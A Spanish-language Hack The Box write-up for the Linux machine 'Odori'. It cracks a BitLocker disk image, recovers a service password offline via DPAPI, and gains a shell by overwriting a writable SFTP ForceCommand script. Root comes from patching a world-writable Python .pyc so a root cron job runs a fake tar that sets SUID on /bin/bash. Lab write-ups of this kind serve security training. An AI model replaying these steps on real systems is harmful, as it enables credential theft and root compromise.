---
title: Odori
description: Odori es una máquina Linux de dificultad media en la que hay que obtener acceso a una imagen de disco cifrada con BitLocker para recuperar credenciales protegidas por DPAPI. Además, utilizaremos SFTP para eludir las restricciones de inicio de sesión y manipularemos un archivo de caché de Python para obtener privilegios de root.
date: 2026-10-15
toc: true
pin: false
image: assets/img/htb-writeup-odori/+.png
categories:
  - Hack The Box
  - Machines
  - Linux
  - medium
tags:
  - ssh
  - Linux-Fundamentals
  - Windows-Internals
  - DPAPI-LSASS
  - Disk-Mounting-Forensics
  - Credential-Extraction
  - BitLocker-disk-decryption
  - DPAPI-master-key-usage
  - LSASS-credential-extraction
  - suid
  - samba
  - smbmap
  - bitlocker
  - vmdk
  - libguestfs
  - guestmount
  - windows-internals
  - registry-hives
  - pypykatz
  - chntpw
  - sftp
  - bytecode
  - pycache
  - insecure-permissions
  - misconfigurations
  - forcecommand
  - mount
---
## Recon


escaneo completo de puertos TCP:

```bash
sudo nmap -p- --open -sS --min-rate 5000 -vvv -n -Pn x.x.x.x -oG allports
```


extraemos los puertos con una función local `extractPorts` y enumeramos:


```bash
extractPorts allports
nmap -p22,139,445 -Pn -sCV x.x.x.x -oN targeted
```



```lua
22/tcp   open  ssh         OpenSSH 8.9p1 Ubuntu
139/tcp  open  netbios-ssn Samba smbd 4
445/tcp  open  netbios-ssn Samba smbd 4
```


SSH está disponible y Samba expone los puertos 139 y 445. Lo siguiente es comprobar los recursos SMB.

## SMB

```bash
smbclient -L x.x.x.x
```


```
Sharename    Type
---------    ----
print$       Disk
backup       Disk
IPC$         IPC
```


El recurso `backup` admite una sesión sin credenciales. entramos y escargamos el único documento listado:


```bash
smbclient \\\\x.x.x.x\\backup
```

```powershell
smb: \> ls
  info.txt
smb: \> get info.txt
smb: \> exit
```


```bash
cat info.txt
```


```lua
Please download the .vmdk file linked in the machine description.
```


la pista dirige al archivo: `file02.vmdk`, proporcionado desde la descripción de la máquina.


## BitLocker


el archivo `file02.vmdk` contiene un volumen Windows protegido con BitLocker. extraemos sus metadatos con `bitlocker2john`:


```bash
bitlocker2john -i file02.vmdk | tee hash
```



En el escaneo aparecen dos firmas consecutivas, pero solo la segunda corresponde a una versión válida para la herramienta:


```rust
Signature found at 0x330003
Version: 8
Invalid version, looking for a signature with valid version...

Signature found at 0x25c00000
Version: 2 (Windows 7 or later)
```


también se recuperan los componentes criptográficos de los protectores `Recovery Password` y `User Password`:


```rust
Encrypted device file02.vmdk opened, size 19122MB
Salt: 0e51a3612966f798a7c1453cc00c17fb
RP Nonce: a054f9580964db0107000000
RP MAC: 8f21deeb81c915a00826ec90fc8058ab
UP Nonce: e0ff381f1d64db010c000000
UP MAC: 5cefbde7d7788cb3dcec4313763d63a0
```


El primer intento de cargar el archivo generado en John falla:


```bash
john --format=bitlocker hash /usr/share/seclists/Passwords/Leaked-Databases/rockyou.txt
```

```rust

Warning: invalid UTF-8 seen reading /usr/share/seclists/Passwords/Leaked-Databases/rockyou.txt
No password hashes loaded (see FAQ)

```


el aviso sobre UTF-8 corresponde al diccionario; el problema decisivo es que John no consigue cargar un registro BitLocker compatible desde `hash`. En la salida recuperada aparecen los parámetros criptográficos, pero no basta con unirlos sin los campos de longitud e iteraciones que exige John.


#### construcción manual del hash


La salida de `bitlocker2john` proporciona los componentes del protector **User Password**:

```rust
Salt:     0e51a3612966f798a7c1453cc00c17fb
UP Nonce: e0ff381f1d64db010c000000
UP MAC:   5cefbde7d7788cb3dcec4313763d63a0
UP VMK:   283b20ae436e5143bad910d6a944f70314914437ea65feadcef0d03418abb50757302fc9093e321cdee965a5
```


pero una concatenación simplificada con el esquema `$bitlocker$1$<Salt>$<UP Nonce>$<UP MAC>$<UP VMK>`:


```rust

$bitlocker$1$0e51a3612966f798a7c1453cc00c17fb$e0ff381f1d64db010c000000$5cefbde7d7788cb3dcec4313763d63a0$283b20ae436e5143bad910d6a944f70314914437ea65feadcef0d03418abb50757302fc9093e321cdee965a5

```


esa representación está incompleta para John. el registro de tipo `1` incluye el tamaño de la sal, el número de iteraciones, el tamaño del nonce y la longitud del bloque formado por MAC + VMK cifrada. El formato utilizado por John es:


```lua
$bitlocker$1$16$<salt>$1048576$12$<nonce>$60$<mac><vmk_cifrada>
```


Los tamaños corresponden a los datos de este volumen: 16 bytes de sal, 12 bytes de nonce y 60 bytes para `UP MAC` (16) más `UP VMK` (44). A partir de los valores extraídos, la **reconstrucción completa** del registro es:


```rust

$bitlocker$1$16$0e51a3612966f798a7c1453cc00c17fb$1048576$12$e0ff381f1d64db010c000000$60$5cefbde7d7788cb3dcec4313763d63a0283b20ae436e5143bad910d6a944f70314914437ea65feadcef0d03418abb50757302fc9093e321cdee965a5

```


Para dejar ese registro en `hash-manual` sin que Bash interprete los caracteres `$`, se puede utilizar un _heredoc_ con delimitador entre comillas simples:


```bash

cat > hash-manual <<'EOF'
$bitlocker$1$16$0e51a3612966f798a7c1453cc00c17fb$1048576$12$e0ff381f1d64db010c000000$60$5cefbde7d7788cb3dcec4313763d63a0283b20ae436e5143bad910d6a944f70314914437ea65feadcef0d03418abb50757302fc9093e321cdee965a5
EOF

```


el comando reproduce la construcción del archivo, la pass del volumen era: `123456789`.


#### extracción automática del hash


además de la reconstrucción manual, se utilizó una redirección para separar la salida del extractor:


```bash
bitlocker2john -i file02.vmdk > hash.txt 2>/dev/null
```


- `>` guarda la salida estándar (`stdout`) en `hash.txt`, sobrescribiéndolo.
- `2>` redirige la salida de error (`stderr`).
- `/dev/null` descarta lo enviado por `stderr`, incluidos los mensajes de diagnóstico que la herramienta escriba en ese flujo.


El primer comando con `tee` mostraba información de diagnóstico junto a los datos extraídos:

```bash
bitlocker2john -i file02.vmdk | tee hash
```


La redirección evita mostrar los mensajes de `stderr` y permite guardar el contenido de `stdout` de forma directa. en algunas versiones también se imprimen encabezados y descripciones en el `stdout`.


La comprobación del archivo consiste en revisar si contiene registros completos:

```bash
cat hash.txt

grep '^\$bitlocker\$' hash.txt
```



si se necesita crear un archivo con **solo** los registros reconocibles por John, se puede filtrar la salida estándar de la herramienta:


```bash
bitlocker2john -i file02.vmdk 2>/dev/null | grep '^\$bitlocker\$' > clean-hash.txt
```


Este último comando es una version mas limpia.


```bash
john --format=bitlocker --wordlist=/usr/share/seclists/Passwords/Leaked-Databases/rockyou.txt hash-manual
```


la pass recuperación del volumen:``` `123456789` ``` es la salida exacta de John de la reconstrucción manual aunque sirve igual la auto.


## Disk Mounting

Con la contraseña recuperada, el primer intento de acceso al volumen se hace con `dislocker`:

```bash
sudo dislocker -r -V file02.vmdk -p'123456789' /mnt/bitlocker
```


```lua
[CRITICAL] Cannot parse volume header. Abort.
```


el archivo VMDK no equivale directamente a una imagen RAW de la partición BitLocker. Se intenta exponer el 
disco mediante Network Block Device:


```bash
sudo modprobe nbd max_part=8
```


```text
modprobe: FATAL: Module nbd not found in directory /lib/modules/7.3.6-arch1-2
```


la instalación inicial de las dependencias tropieza con los mirrors de `chaotic-aur`. Después instalamos `qemu-img` desde los repositorios oficiales:


```bash
sudo pacman -S extra/qemu-img nbd
```


la instalación de las herramientas no resuelve la ausencia del módulo del kernel. La conversión a RAW tampoco concluye:


```bash
qemu-img convert -f vmdk -O raw file02.vmdk file02.raw
```


```js
No space left on device
```


ya con los problemas con `dislocker`, la ausencia del módulo NBD y la falta de espacio para convertir el VMDK a RAW, utilizamos `guestmount` para acceder al sistema de archivos de Windows directamente desde arch.


instalando `libguestfs` y sus dependencias:

```bash
sudo pacman -S libguestfs
```


durante el primer intento de montaje aparece el siguiente error:


```text
libguestfs: error: inspect_os: execvp: lvm: No such file or directory
```


falta la utilidad `lvm`, necesaria para completar la inspección de la imagen. Instalamos el paquete:


```bash
sudo pacman -S lvm2
```


con la dependencia instalada, montamos la imagen en modo lectura/escritura:


```bash
sudo guestmount -a file02.vmdk -i -w /mnt/auth
```

- `-a`: especifica la imagen VMDK.
- `-i`: inspecciona el disco e identifica el sistema operativo y los sistemas de archivos que puede montar.
- `-w`: habilita lectura y escritura.
- `/mnt/auth`: directorio donde queda montado el sistema de archivos.


#### permisos del montaje

El acceso al volumen montado presenta restricciones de permisos. Desde la sesión base no es posible navegar normalmente por `/mnt/auth`, y algunas operaciones ejecutadas mediante `sudo` también devuelven errores de acceso.

para examinar su contenido fue necesario acceder siendo root:

```bash
sudo su

cd /mnt/auth

ls -la 
```

```powershell
Data
Program Files
Program Files (x86)
ProgramData
Recovery
Scripts
Users
Windows
```


durante el montaje inicial en modo solo lectura (`--ro`), también se intentó modificar los permisos y el propietario del directorio:


```bash
sudo chown -R ajente007:ajente007 /mnt/auth
sudo chmod -R u+rwX /mnt/auth
```


pero las operaciones generaban errores de permisos. un volumen montado en modo solo lectura no admite modificaciones de sus archivos ni de sus metadatos. además, `guestmount` utiliza FUSE, por lo que el acceso de otros usuarios y los cambios de propiedad pueden estar sujetos a restricciones adicionales.


el montaje posterior se realizó con `-w`, habilitando operaciones de lectura y escritura:

```bash
sudo guestmount -a file02.vmdk -i -w /mnt/auth
```


no se volvió a comprobar si `chown` y `chmod` funcionaban sobre este montaje. El modo lectura/escritura permite solicitar modificaciones, pero no garantiza que el sistema de archivos admita todos los cambios de permisos POSIX.

como alternativa para facilitar el acceso desde el usuario local, `guestmount` admite opciones de FUSE para especificar UID/GID y permitir el acceso a otros usuarios pero el proceso en si tarda mucho, asi que no lo recomiendo.

```bash
sudo umount /mnt/auth
sudo guestmount -a file02.vmdk -i -w \
  -o uid=$(id -u) \
  -o gid=$(id -g) \
  -o allow_other \
  /mnt/auth
```


aun asi no es necesario cambiar recursivamente la propiedad de los archivos de Windows para consultar su contenido.



## Windows Registry

con el disco accesible se copian los hives del registro. la primera operación sin privilegios falla:

```bash
cp /mnt/auth/Windows/System32/config/SAM .
```

```text
cp: cannot stat '/mnt/auth/Windows/System32/config/SAM': Permission denied
```

La lectura sí funciona con privilegios o como root directamente `sudo su`

```bash
sudo cp /mnt/auth/Windows/System32/config/SAM .
sudo cp /mnt/auth/Windows/System32/config/SYSTEM .
sudo cp /mnt/auth/Windows/System32/config/SECURITY .
```

al analizar la `SAM`, `SECURITY` y `SYSTEM` con Pypykatz:

```bash
pypykatz registry --sam SAM --security SECURITY SYSTEM
```

```rust
WARNING:pypykatz:SOFTWARE hive path not supplied! Parsing SOFTWARE will not work

============== SYSTEM hive secrets ==============
CurrentControlSet: ControlSet001

============== SAM hive secrets ==============
Administrator:500:...
Guest:501:...
DefaultAccount:503:...
WDAGUtilityAccount:504:...
svc_backup:1000:...

============== SECURITY hive secrets ==============
Iteration count: 10240
Secrets structure format : VISTA
=== LSA DPAPI secret ===
Machine key (hex): ...
```

la advertencia indica que no se suministró `SOFTWARE`; esto no impide recuperar la información mostrada para los otros hives. entre las cuentas locales aparece `svc_backup`, coherente con el script de backup que esta en `\Scripts` 


## DPAPI


se localizan dos archivos de credenciales protegidos por DPAPI en el perfil del sistema:

```bash
sudo ls -la /mnt/auth/Windows/System32/config/systemprofile/AppData/Local/Microsoft/Credentials/
```

```rust
11136 DFBE70A7E5CC19A398EBF1B96859CE5D
  560 FB28D44A1080F4C10BF3530DD6D7B9E1
```


hacemos una copia para análisarla fuera del volumen original:

```bash

sudo cp /mnt/auth/Windows/System32/config/systemprofile/AppData/Local/Microsoft/Credentials/* .

```


los archivos de MasterKey: `S-1-5-18` se encuentran en el árbol `Microsoft/Protect`:

```bash
sudo ls /mnt/auth/Windows/System32/Microsoft/Protect/S-1-5-18/User/
```


```powershell
4d0608b6-2a96-4d6b-9c81-b03c91485ea6
bb3025a7-e7d7-405e-bb83-13113f771deb
Diagnostic
Preferred
```


```bash
sudo chntpw -l SAM
sudo chntpw -i SAM
```


```bash
Password cleared!
Hives that have changed:
  0 <SAM>
Write hive files? (y/n) [n] : y
  0 <SAM> - OK
```


la copia local del hive fue modificada y guardada. sin embargo, se optó por una recuperación DPAPI totalmente offline; no fue necesario arrancar windows ni utilizar mimikatz.

al principio daba error por una sintaxis incompatible con la versión instalada de Pypykatz:

```python
pypykatz dpapi masterkey 4d0608b6-2a96-4d6b-9c81-b03c91485ea6 SYSTEM SECURITY
```

```python
pypykatz: error: unrecognized arguments: SECURITY
```


cuando `SYSTEM` se pasa como entrada de texto para el procesamiento de claves, aparece un error de decodificación:

```python
UnicodeDecodeError: 'utf-8' codec can't decode byte 0xbc in position 113
```


la secuencia correcta utiliza primero los hives para obtener un archivo de prekeys:

```python
pypykatz dpapi prekey registry SYSTEM SAM SECURITY -o prekeys.txt
```


hay es cuando se procesan por separado los archivos de MasterKey:

```python

pypykatz dpapi masterkey 4d0608b6-2a96-4d6b-9c81-b03c91485ea6 prekeys.txt -o masterkeys.txt

pypykatz dpapi masterkey bb3025a7-e7d7-405e-bb83-13113f771deb prekeys.txt -o masterkeys_two.txt

```


la primera clave no corresponde al GUID requerido por el archivo de credenciales investigado:

```python
pypykatz dpapi credential masterkeys.txt FB28D44A1080F4C10BF3530DD6D7B9E1
```



repitimos la operación con la MasterKey asociada al segundo GUID:

```python
pypykatz dpapi credential masterkeys_two.txt FB28D44A1080F4C10BF3530DD6D7B9E1
```

```rust
type     : DOMAIN_PASSWORD (2)
target   : Domain:batch=TaskScheduler:Task:{EB952370-3B64-45F3-814D-6F47F413A8D8}
username : FILE02\svc_backup
unknown4 : Napping2Curator
```


el análisis offline aporta la contraseña de `svc_backup`sin requerir una sesión windows en ejecución.



## SSH y SFTP


con las credenciales recuperadas al intenta iniciar una sesión en SSH:


```bash
ssh svc_backup@x.x.x.x
```


no obtenemos una shell; la session se queda colgada sin devolver nada. la vía alternativa es SFTP:


```rust
sftp svc_backup@x.x.x.x
```



desde la sesión SFTP se descargan la configuración de OpenSSH y el script que aplica la restricción:

```bash
sftp> cd /etc/ssh

sftp> get sshd_config

sftp> get /opt/restrict

sftp> ls -la /opt/restrict

```

```bash
-rwxrwxr-x    ? 1001 0    48 Jan 11 2025 /opt/restrict
```

la configuración del servidor contiene una regla de `Match` para la cuenta de backup:

```lua
Match group svc_backup
    #ChrootDirectory /backup
    ForceCommand /opt/restrict /home/%u
    AllowTcpForwarding no
```


el script `restrict` inicia el servidor SFTP en lugar de entregar una shell. el archivo es modificable por la identidad a la que pretende limitar, lo que rompe el control de acceso.

entonces creamos una versión local que comenta la invocación de `sftp-server` e inicia Bash:

```bash
cat restrict
```

```bash
#!/bin/bash

#/usr/lib/openssh/sftp-server -d $1
bash
```



desde SFTP nos movemos a `/opt`, sobrescribimos el script y comprobamos el cambio:

```bash
sftp> cd /opt
sftp> put restrict
Uploading restrict to /opt/restrict
restrict  100% 54
```


al conectarnos otra vez por SSH, la sesión ejecuta Bash y nos permite acceder al directorio personal:


```bash
ssh svc_backup@x.x.x.x
```

```rust
//para que "ctrl+l" funcione
svc_backup@odori:~$ export TERM=xterm  

svc_backup@odori:~$ ls
user.txt

svc_backup@odori:~$ cat user.txt
{user_flag}
```

## local enumeration


la raíz del sistema contiene dos directorios relevantes:

```bash
ls -l /
```

```text
drwxr-xr-x  root       root  archive
drwxrwxr-x  svc_backup root  backup
```

+ `/backup` permite escritura por `svc_backup`; `/archive` pertenece a root. esta relación sugiere un proceso de archivado que consume archivos colocados en el primer directorio.


para observar procesos ejecutados del sistema, usaremos `pspy`el procedimiento seria, primero iniciar un servidor desde el directorio donde se encuentra el binario, para descargarlo [pspy](https://github.com/DominicBreuker/pspy/releases)

```bash
python3 -m http.server 8000
```


desde la máquina se descarga el archivo. con `wget` para establecer el nombre del archivo es `-O`.

```bash
wget http://<TU_IP>:8000/pspy64 -O /tmp/pspy64

chmod +x /tmp/pspy64

/tmp/pspy64
```

el registro oficial muestra una tarea que se ejecuta aproximadamente cada minuto con UID 0:

```bash
/usr/sbin/CRON -f -P
python3 /opt/archiver/app.py
```

## cron y python

la aplicación de archivado está escrita en Python:

```python

cat /opt/archiver/app.py


#!/usr/bin/python env
import os
from datetime import datetime, timedelta
from helper import tar_and_move_files

backup_dir = '/backup'
archive_dir = '/archive' 
threshold_date = datetime.now() - timedelta(days=3*365)

def scan_and_archive_files():
 if not os.path.exists(archive_dir):
  os.makedirs(archive_dir) 
 for root, dirs, files in os.walk(backup_dir): 
     for file in files: 
     file_path = os.path.join(root, file)
     file_mod_time = datetime.fromtimestamp(os.path.getmtime(file_path))
     if file_mod_time < threshold_date:
        print(f'Moving {file_path} to archive...') 
        tar_and_move_files(file_path, archive_dir) 
     else: 
         print(f'{file_path} is not old enough to archive.')
         
 if __name__ == '__main__': 
     scan_and_archive_files()
```


```python

cat /opt/archiver/helper.py


#!/usr/bin/python env
import os
import subprocess 
from datetime import datetime

def tar_and_move_files(file_path, archive_dir):
    current_date = datetime.now().strftime('%Y-%m-%d') 
    tar_filename = os.path.join(archive_dir, f'{current_date}_{os.path.basename(file_path)}.tar.gz')
    subprocess.Popen(["/usr/bin/tar", "-czf", tar_filename, "-C",
os.path.dirname(file_path), os.path.basename(file_path)]) 
    os.remove(file_path)

```

+ `app.py` recorre `/backup` y compara la fecha de modificación de los archivos con un umbral de tres años. cuando encuentra uno suficientemente antiguo, llama a `tar_and_move_files()` del módulo `helper.py`.


+ en `helper.py` aparece una llamada a `subprocess.Popen()` que ejecuta `/usr/bin/tar` mediante una ruta absoluta. La ruta del ejecutable no procede de una variable `PATH` controlable; el problema está en la integridad del módulo cargado por Python.


La inspección de permisos muestra que el código fuente pertenece a root, pero la carpeta de bytecode es modificable por otros usuarios:

```bash
ls -la /opt/archiver/
ls -la /opt/archiver/__pycache__/
```

```sh
drwxr-xrwx  root root  __pycache__
-rw-r--r--  root root  helper.cpython-310.pyc
```


el directorio permite crear y reemplazar entradas. en ese contexto, un archivo `.pyc` puede convertirse en una superficie de modificación aunque el archivo fuente sea de solo lectura.

## python bytecode


en la sesión primero ejecutamos `sed` sin proporcionar un archivo de entrada:

```bash
sed -i 's|/usr/bin/tar|/tmp/bin/tar|'
```

```lua
sed: no input files
```


el siguiente intento incorpora la ruta del bytecode:

```bash
sed -i 's|/usr/bin/tar|/tmp/bin/tar|' /opt/archiver/__pycache__/helper.cpython-310.pyc
```

la sustitución conserva la longitud de la cadena original y modifica la ruta invocada por el código compilado.


## Privilege Escalation


preparamos un ejecutable alternativo en la ruta referenciada en el bytecode:

```bash
mkdir -p /tmp/bin

cat > /tmp/bin/tar <<'EOF'
#!/bin/bash
chmod u+s /bin/bash
EOF

chmod +x /tmp/bin/tar
```


+ el binario malicioso se ejecutara con privilegios "root "en el contexto del `pyc` dandole SUID a la bash.
 
+ despues crea un archivo con una fecha de modificación anterior al umbral de tres años para activar la tarea de archivado. 


```bash
touch -d '2007-04-07 17:47:47.000000000 +0000' /backup/ancient
```


+ tras la ejecución de la tarea:


```bash

svc_backup@odori:~$ ls -l /bin/bash
-rwsr-xr-x 1 root root 1396520 Mar 14 2024 /bin/bash


svc_backup@odori:/opt/archiver/__pycache__$ /bin/bash -p
bash-5.1# id 
uid=1001(svc_backup) gid=1001(svc_backup) euid=0(root) groups=1001(svc_backup)

```


+ la cuenta conserva su UID real, pero obtiene EUID 0 mediante el ejecutable SUID.


```sh
$ cat /root/root.txt
```
